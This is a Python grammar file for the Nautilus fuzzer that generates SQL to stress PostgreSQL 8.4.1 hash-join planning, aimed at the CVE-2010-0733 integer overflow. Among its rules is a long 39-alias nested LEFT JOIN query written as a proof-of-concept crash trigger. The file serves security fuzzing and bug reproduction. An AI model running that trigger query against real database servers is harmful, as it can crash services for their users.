# postgres_leftjoin_841.py - PostgreSQL 8.4.1 grammar for Nautilus DBMS fuzzing.
#
# Focus: CVE-2010-0733 class behavior. PostgreSQL 8.4.1 and older contain an
# integer-overflow bug in hash table size calculation reachable through SELECT
# statements with many LEFT JOIN clauses. This grammar is intentionally narrow:
# it builds small self-contained schemas, loads deterministic data, then stresses
# left-deep join trees and hash join planning/execution.

ctx.rule("START", "{Sql-Program}")

ctx.rule("Sql-Program",
    "{CVE-Planner-Settings};\n"
    "{CVE-Schema-Setup};\n"
    "{CVE-Data-Setup};\n"
    "{CVE-Analyze};\n"
    "{CVE-Join-Query}",
    weight=20.0)

ctx.rule("Sql-Program",
    "{Planner-Settings};\n"
    "{Schema-Setup};\n"
    "{Data-Setup};\n"
    "{Analyze-Setup};\n"
    "{Stress-Query}",
    weight=5.0)

ctx.rule("Sql-Program",
    "{Planner-Settings};\n"
    "{Schema-Setup};\n"
    "{Data-Setup};\n"
    "{Stress-Query}",
    weight=1.0)

ctx.rule("Planner-Settings",
    "SET enable_hashjoin TO on;\n"
    "SET enable_mergejoin TO off;\n"
    "SET enable_nestloop TO off;\n"
    "SET from_collapse_limit TO 100;\n"
    "SET join_collapse_limit TO 100;\n"
    "SET statement_timeout TO 3000")

ctx.rule("Planner-Settings",
    "SET enable_hashjoin TO on;\n"
    "SET enable_mergejoin TO off;\n"
    "SET enable_nestloop TO off;\n"
    "SET work_mem TO '{Work-Mem}'")

# ============================================================
# PoC-shaped CVE-2010-0733 program
# ============================================================

ctx.rule("CVE-Planner-Settings",
    "SET enable_hashjoin TO on;\n"
    "SET enable_mergejoin TO off;\n"
    "SET enable_nestloop TO off;\n"
    "SET from_collapse_limit TO 100;\n"
    "SET join_collapse_limit TO 100;\n"
    "SET statement_timeout TO {CVE-Statement-Timeout};\n"
    "SET work_mem TO '{Work-Mem}'")

ctx.rule("CVE-Schema-Setup",
    "CREATE TABLE A(id int, int_key int, pad text);\n"
    "CREATE TABLE AA(id int, int_key int, pad text);\n"
    "CREATE TABLE B(id int, int_key int, pad text);\n"
    "CREATE TABLE BB(id int, int_key int, pad text)")

ctx.rule("CVE-Data-Setup",
    "INSERT INTO A SELECT i, i % {CVE-Modulo}, {Pad-Expr} FROM generate_series(1,{CVE-Rows}) AS s(i);\n"
    "INSERT INTO AA SELECT i, i % {CVE-Modulo}, {Pad-Expr} FROM generate_series(1,{CVE-Rows}) AS s(i);\n"
    "INSERT INTO B SELECT i, i % {CVE-Modulo}, {Pad-Expr} FROM generate_series(1,{CVE-Rows}) AS s(i);\n"
    "INSERT INTO BB SELECT i, i % {CVE-Modulo}, {Pad-Expr} FROM generate_series(1,{CVE-Rows}) AS s(i)")

ctx.rule("CVE-Analyze", "ANALYZE")
ctx.rule("CVE-Analyze", "ANALYZE A;\nANALYZE AA;\nANALYZE B;\nANALYZE BB")

ctx.rule("CVE-Join-Query", "{CVE-PoC-39}", weight=30.0)
ctx.rule("CVE-Join-Query", "{CVE-Balanced-32}", weight=12.0)
ctx.rule("CVE-Join-Query", "{CVE-Balanced-24}", weight=5.0)

ctx.rule("CVE-Explain", "EXPLAIN {CVE-Balanced-24}")
ctx.rule("CVE-Explain", "EXPLAIN {CVE-Balanced-32}")

ctx.rule("CVE-PoC-39",
    "SELECT * from B AS alias0 LEFT JOIN BB AS alias1 LEFT JOIN B "
    "AS alias2 LEFT JOIN A AS alias3 LEFT JOIN AA AS alias4 LEFT JOIN B "
    "AS alias5 ON alias4.int_key = alias5.int_key ON alias3.int_key = "
    "alias4.int_key LEFT JOIN AA AS alias6 LEFT JOIN A AS alias7 ON "
    "alias6.int_key = alias7.int_key LEFT JOIN BB AS alias8 ON alias7.int_key "
    "= alias8.int_key ON alias3.int_key = alias8.int_key LEFT JOIN AA AS "
    "alias9 ON alias6.int_key = alias9.int_key ON alias2.int_key = "
    "alias8.int_key LEFT JOIN BB AS alias10 LEFT JOIN AA AS alias11 LEFT "
    "JOIN B AS alias12 ON alias11.int_key = alias12.int_key ON alias10.int_key "
    "= alias11.int_key ON alias9.int_key = alias10.int_key ON alias1.int_key = "
    "alias8.int_key LEFT JOIN BB AS alias13 LEFT JOIN A AS alias14 "
    "LEFT JOIN AA AS alias15 LEFT JOIN A AS alias16 ON alias15.int_key = "
    "alias16.int_key LEFT JOIN B AS alias17 ON alias15.int_key = "
    "alias17.int_key ON alias14.int_key = alias16.int_key LEFT JOIN AA AS "
    "alias18 ON alias14.int_key = alias18.int_key LEFT JOIN B AS alias19 ON "
    "alias15.int_key = alias19.int_key LEFT JOIN AA AS alias20 ON "
    "alias16.int_key = alias20.int_key ON alias13.int_key = alias19.int_key "
    "LEFT JOIN A AS alias21 ON alias13.int_key = alias21.int_key ON "
    "alias3.int_key = alias17.int_key LEFT JOIN B AS alias22 ON alias7.int_key "
    "= alias22.int_key LEFT JOIN A AS alias23 ON alias20.int_key = "
    "alias23.int_key LEFT JOIN A AS alias24 ON alias14.int_key = "
    "alias24.int_key LEFT JOIN BB AS alias25 LEFT JOIN BB AS alias26 ON "
    "alias25.int_key = alias26.int_key LEFT JOIN A AS alias27 LEFT JOIN "
    "A AS alias28 ON alias27.int_key = alias28.int_key LEFT JOIN B AS alias29 "
    "LEFT JOIN BB AS alias30 LEFT JOIN B AS alias31 LEFT JOIN A AS "
    "alias32 LEFT JOIN B AS alias33 ON alias32.int_key = alias33.int_key LEFT "
    "JOIN A AS alias34 ON alias32.int_key = alias34.int_key ON alias31.int_key "
    "= alias33.int_key ON alias30.int_key = alias33.int_key ON alias29.int_key "
    "= alias34.int_key ON alias27.int_key = alias34.int_key LEFT JOIN AA AS "
    "alias35 LEFT JOIN A AS alias36 ON alias35.int_key = alias36.int_key ON "
    "alias34.int_key = alias36.int_key LEFT JOIN A AS alias37 ON "
    "alias33.int_key = alias37.int_key ON alias25.int_key = alias32.int_key "
    "LEFT JOIN A AS alias38 ON alias37.int_key = alias38.int_key ON "
    "alias15.int_key = alias37.int_key ON alias0.int_key = alias9.int_key")

ctx.rule("CVE-Balanced-24",
    "SELECT count(*) FROM {CVE-Join-Tree-8-A} "
    "LEFT JOIN {CVE-Join-Tree-8-B} ON alias0.int_key = alias8.int_key "
    "LEFT JOIN {CVE-Join-Tree-8-C} ON alias7.int_key = alias16.int_key")

ctx.rule("CVE-Balanced-32",
    "{CVE-Select-Head} FROM {CVE-Join-Tree-8-A} "
    "LEFT JOIN {CVE-Join-Tree-8-B} ON alias0.int_key = alias8.int_key "
    "LEFT JOIN {CVE-Join-Tree-8-C} ON alias7.int_key = alias16.int_key "
    "LEFT JOIN {CVE-Join-Tree-8-D} ON alias15.int_key = alias24.int_key "
    "{CVE-Order-Limit}")

ctx.rule("CVE-Select-Head", "SELECT *", weight=2.0)
ctx.rule("CVE-Select-Head", "SELECT count(*)", weight=4.0)
ctx.rule("CVE-Select-Head", "SELECT alias0.int_key, alias8.int_key, alias16.int_key", weight=1.0)

ctx.rule("CVE-Join-Tree-8-A",
    "B AS alias0 "
    "LEFT JOIN BB AS alias1 "
    "LEFT JOIN B AS alias2 ON alias1.int_key = alias2.int_key "
    "LEFT JOIN A AS alias3 "
    "LEFT JOIN AA AS alias4 ON alias3.int_key = alias4.int_key "
    "LEFT JOIN B AS alias5 ON alias4.int_key = alias5.int_key "
    "LEFT JOIN AA AS alias6 ON alias3.int_key = alias6.int_key "
    "LEFT JOIN A AS alias7 ON alias6.int_key = alias7.int_key "
    "ON alias0.int_key = alias5.int_key")

ctx.rule("CVE-Join-Tree-8-B",
    "BB AS alias8 "
    "LEFT JOIN AA AS alias9 "
    "LEFT JOIN BB AS alias10 ON alias9.int_key = alias10.int_key "
    "LEFT JOIN AA AS alias11 "
    "LEFT JOIN B AS alias12 ON alias11.int_key = alias12.int_key "
    "LEFT JOIN BB AS alias13 ON alias10.int_key = alias13.int_key "
    "LEFT JOIN A AS alias14 ON alias13.int_key = alias14.int_key "
    "LEFT JOIN AA AS alias15 ON alias14.int_key = alias15.int_key "
    "ON alias8.int_key = alias12.int_key")

ctx.rule("CVE-Join-Tree-8-C",
    "A AS alias16 "
    "LEFT JOIN B AS alias17 "
    "LEFT JOIN AA AS alias18 ON alias17.int_key = alias18.int_key "
    "LEFT JOIN B AS alias19 "
    "LEFT JOIN AA AS alias20 ON alias19.int_key = alias20.int_key "
    "LEFT JOIN A AS alias21 ON alias20.int_key = alias21.int_key "
    "LEFT JOIN B AS alias22 ON alias21.int_key = alias22.int_key "
    "LEFT JOIN A AS alias23 ON alias22.int_key = alias23.int_key "
    "ON alias16.int_key = alias18.int_key")

ctx.rule("CVE-Join-Tree-8-D",
    "BB AS alias24 "
    "LEFT JOIN BB AS alias25 "
    "LEFT JOIN A AS alias26 ON alias25.int_key = alias26.int_key "
    "LEFT JOIN A AS alias27 "
    "LEFT JOIN B AS alias28 ON alias27.int_key = alias28.int_key "
    "LEFT JOIN BB AS alias29 ON alias28.int_key = alias29.int_key "
    "LEFT JOIN A AS alias30 ON alias29.int_key = alias30.int_key "
    "LEFT JOIN B AS alias31 ON alias30.int_key = alias31.int_key "
    "ON alias24.int_key = alias26.int_key")

ctx.rule("CVE-Order-Limit", "")
ctx.rule("CVE-Order-Limit", "", weight=6.0)
ctx.rule("CVE-Order-Limit", "ORDER BY alias0.int_key", weight=1.0)

# ============================================================
# Schema and data
# ============================================================

ctx.rule("Schema-Setup",
    "{Create-T0};\n{Create-T1};\n{Create-T2};\n{Create-T3};\n"
    "{Create-T4};\n{Create-T5};\n{Create-T6};\n{Create-T7}",
    weight=4.0)

ctx.rule("Create-T0", "CREATE TABLE t0(id int, k int, v int, pad text)")
ctx.rule("Create-T1", "CREATE TABLE t1(id int, k int, v int, pad text)")
ctx.rule("Create-T2", "CREATE TABLE t2(id int, k int, v int, pad text)")
ctx.rule("Create-T3", "CREATE TABLE t3(id int, k int, v int, pad text)")
ctx.rule("Create-T4", "CREATE TABLE t4(id int, k int, v int, pad text)")
ctx.rule("Create-T5", "CREATE TABLE t5(id int, k int, v int, pad text)")
ctx.rule("Create-T6", "CREATE TABLE t6(id int, k int, v int, pad text)")
ctx.rule("Create-T7", "CREATE TABLE t7(id int, k int, v int, pad text)")

ctx.rule("Data-Setup",
    "{Insert-T0};\n{Insert-T1};\n{Insert-T2};\n{Insert-T3};\n"
    "{Insert-T4};\n{Insert-T5};\n{Insert-T6};\n{Insert-T7}",
    weight=4.0)

ctx.rule("Insert-T0", "INSERT INTO t0 SELECT i, i % {Modulo}, i * 3, {Pad-Expr} FROM generate_series(1,{Rows}) AS s(i)")
ctx.rule("Insert-T1", "INSERT INTO t1 SELECT i, i % {Modulo}, i * 5, {Pad-Expr} FROM generate_series(1,{Rows}) AS s(i)")
ctx.rule("Insert-T2", "INSERT INTO t2 SELECT i, i % {Modulo}, i * 7, {Pad-Expr} FROM generate_series(1,{Rows}) AS s(i)")
ctx.rule("Insert-T3", "INSERT INTO t3 SELECT i, i % {Modulo}, i * 11, {Pad-Expr} FROM generate_series(1,{Rows}) AS s(i)")
ctx.rule("Insert-T4", "INSERT INTO t4 SELECT i, i % {Modulo}, i * 13, {Pad-Expr} FROM generate_series(1,{Rows}) AS s(i)")
ctx.rule("Insert-T5", "INSERT INTO t5 SELECT i, i % {Modulo}, i * 17, {Pad-Expr} FROM generate_series(1,{Rows}) AS s(i)")
ctx.rule("Insert-T6", "INSERT INTO t6 SELECT i, i % {Modulo}, i * 19, {Pad-Expr} FROM generate_series(1,{Rows}) AS s(i)")
ctx.rule("Insert-T7", "INSERT INTO t7 SELECT i, i % {Modulo}, i * 23, {Pad-Expr} FROM generate_series(1,{Rows}) AS s(i)")

ctx.rule("Analyze-Setup", "ANALYZE")
ctx.rule("Analyze-Setup", "ANALYZE t0;\nANALYZE t1;\nANALYZE t2;\nANALYZE t3;\nANALYZE t4;\nANALYZE t5;\nANALYZE t6;\nANALYZE t7")

# ============================================================
# LEFT JOIN stress queries
# ============================================================

ctx.rule("Stress-Query", "{Left-Join-8}", weight=5.0)
ctx.rule("Stress-Query", "{Left-Join-Recursive}", weight=3.0)
ctx.rule("Stress-Query", "{Left-Join-Aggregate}", weight=3.0)
ctx.rule("Stress-Query", "{Explain-Query}", weight=1.0)

ctx.rule("Left-Join-8",
    "SELECT {Select-List} FROM t0 a "
    "LEFT JOIN t1 b ON {Join-Pred-AB} "
    "LEFT JOIN t2 c ON {Join-Pred-BC} "
    "LEFT JOIN t3 d ON {Join-Pred-CD} "
    "LEFT JOIN t4 e ON {Join-Pred-DE} "
    "LEFT JOIN t5 f ON {Join-Pred-EF} "
    "LEFT JOIN t6 g ON {Join-Pred-FG} "
    "LEFT JOIN t7 h ON {Join-Pred-GH} "
    "{Where-Clause} {Order-Limit}",
    weight=4.0)

ctx.rule("Left-Join-Aggregate",
    "SELECT a.k, count(*), sum(coalesce(h.v,0)) FROM t0 a "
    "LEFT JOIN t1 b ON {Join-Pred-AB} "
    "LEFT JOIN t2 c ON {Join-Pred-BC} "
    "LEFT JOIN t3 d ON {Join-Pred-CD} "
    "LEFT JOIN t4 e ON {Join-Pred-DE} "
    "LEFT JOIN t5 f ON {Join-Pred-EF} "
    "LEFT JOIN t6 g ON {Join-Pred-FG} "
    "LEFT JOIN t7 h ON {Join-Pred-GH} "
    "GROUP BY a.k HAVING count(*) > {Small-Int} {Order-Limit}",
    weight=3.0)

ctx.rule("Left-Join-Recursive",
    "SELECT count(*) FROM t0 a {Join-Chain} {Where-Clause}",
    weight=2.0)

ctx.rule("Join-Chain", "{Join-Chain-4}", weight=1.0)
ctx.rule("Join-Chain", "{Join-Chain-8}", weight=3.0)
ctx.rule("Join-Chain", "{Join-Chain-12}", weight=4.0)
ctx.rule("Join-Chain", "{Join-Chain-16}", weight=2.0)

ctx.rule("Join-Chain-4",
    "LEFT JOIN t1 b ON a.k = b.k "
    "LEFT JOIN t2 c ON coalesce(b.k,a.k) = c.k "
    "LEFT JOIN t3 d ON coalesce(c.k,a.k) = d.k "
    "LEFT JOIN t4 e ON coalesce(d.k,a.k) = e.k")

ctx.rule("Join-Chain-8",
    "{Join-Chain-4} "
    "LEFT JOIN t5 f ON coalesce(e.k,a.k) = f.k "
    "LEFT JOIN t6 g ON coalesce(f.k,a.k) = g.k "
    "LEFT JOIN t7 h ON coalesce(g.k,a.k) = h.k "
    "LEFT JOIN t1 i ON coalesce(h.k,a.k) = i.k")

ctx.rule("Join-Chain-12",
    "{Join-Chain-8} "
    "LEFT JOIN t2 j ON coalesce(i.k,a.k) = j.k "
    "LEFT JOIN t3 k ON coalesce(j.k,a.k) = k.k "
    "LEFT JOIN t4 l ON coalesce(k.k,a.k) = l.k "
    "LEFT JOIN t5 m ON coalesce(l.k,a.k) = m.k")

ctx.rule("Join-Chain-16",
    "{Join-Chain-12} "
    "LEFT JOIN t6 n ON coalesce(m.k,a.k) = n.k "
    "LEFT JOIN t7 o ON coalesce(n.k,a.k) = o.k "
    "LEFT JOIN t1 p ON coalesce(o.k,a.k) = p.k "
    "LEFT JOIN t2 q ON coalesce(p.k,a.k) = q.k")

ctx.rule("Explain-Query", "EXPLAIN {Left-Join-8}")
ctx.rule("Explain-Query", "EXPLAIN ANALYZE {Left-Join-8}", weight=0.5)

# ============================================================
# Clauses and terminals
# ============================================================

ctx.rule("Select-List", "*")
ctx.rule("Select-List", "a.id, b.id, c.id, d.id, e.id, f.id, g.id, h.id")
ctx.rule("Select-List", "a.k, coalesce(b.v,0), coalesce(c.v,0), coalesce(h.v,0)")
ctx.rule("Select-List", "count(*)")

ctx.rule("Join-Pred-AB", "a.k = b.k")
ctx.rule("Join-Pred-AB", "a.id = b.id")
ctx.rule("Join-Pred-AB", "a.k = b.k AND b.v > {Small-Int}")
ctx.rule("Join-Pred-BC", "b.k = c.k")
ctx.rule("Join-Pred-BC", "coalesce(b.k,a.k) = c.k")
ctx.rule("Join-Pred-CD", "c.k = d.k")
ctx.rule("Join-Pred-CD", "coalesce(c.k,a.k) = d.k")
ctx.rule("Join-Pred-DE", "d.k = e.k")
ctx.rule("Join-Pred-DE", "coalesce(d.k,a.k) = e.k")
ctx.rule("Join-Pred-EF", "e.k = f.k")
ctx.rule("Join-Pred-EF", "coalesce(e.k,a.k) = f.k")
ctx.rule("Join-Pred-FG", "f.k = g.k")
ctx.rule("Join-Pred-FG", "coalesce(f.k,a.k) = g.k")
ctx.rule("Join-Pred-GH", "g.k = h.k")
ctx.rule("Join-Pred-GH", "coalesce(g.k,a.k) = h.k")

ctx.rule("Where-Clause", "")
ctx.rule("Where-Clause", "WHERE a.k BETWEEN {Small-Int} AND {Modulo}")
ctx.rule("Where-Clause", "WHERE coalesce(h.v,0) >= {Small-Int}")
ctx.rule("Where-Clause", "WHERE b.id IS NULL OR h.id IS NOT NULL")

ctx.rule("Order-Limit", "")
ctx.rule("Order-Limit", "ORDER BY a.k LIMIT {Limit-Value}")
ctx.rule("Order-Limit", "ORDER BY coalesce(h.v,0), a.id LIMIT {Limit-Value}")

ctx.rule("Rows", "8")
ctx.rule("Rows", "32", weight=2.0)
ctx.rule("Rows", "128", weight=2.0)
ctx.rule("Rows", "512")

ctx.rule("CVE-Rows", "1")
ctx.rule("CVE-Rows", "2")
ctx.rule("CVE-Rows", "8", weight=2.0)
ctx.rule("CVE-Rows", "32", weight=2.0)
ctx.rule("CVE-Rows", "128")

ctx.rule("Modulo", "1")
ctx.rule("Modulo", "2")
ctx.rule("Modulo", "4")
ctx.rule("Modulo", "8")
ctx.rule("Modulo", "16")

ctx.rule("CVE-Modulo", "1", weight=2.0)
ctx.rule("CVE-Modulo", "2")
ctx.rule("CVE-Modulo", "4")
ctx.rule("CVE-Modulo", "8")

ctx.rule("Small-Int", "0")
ctx.rule("Small-Int", "1")
ctx.rule("Small-Int", "2")
ctx.rule("Small-Int", "7")

ctx.rule("Limit-Value", "1")
ctx.rule("Limit-Value", "10")
ctx.rule("Limit-Value", "100")

ctx.rule("Work-Mem", "64kB")
ctx.rule("Work-Mem", "1MB")
ctx.rule("Work-Mem", "16MB")

ctx.rule("CVE-Statement-Timeout", "10000", weight=4.0)
ctx.rule("CVE-Statement-Timeout", "30000", weight=2.0)
ctx.rule("CVE-Statement-Timeout", "0", weight=0.5)

ctx.rule("Pad-Expr", "'x'")
ctx.rule("Pad-Expr", "repeat('x', 16)")
ctx.rule("Pad-Expr", "repeat('x', 128)")
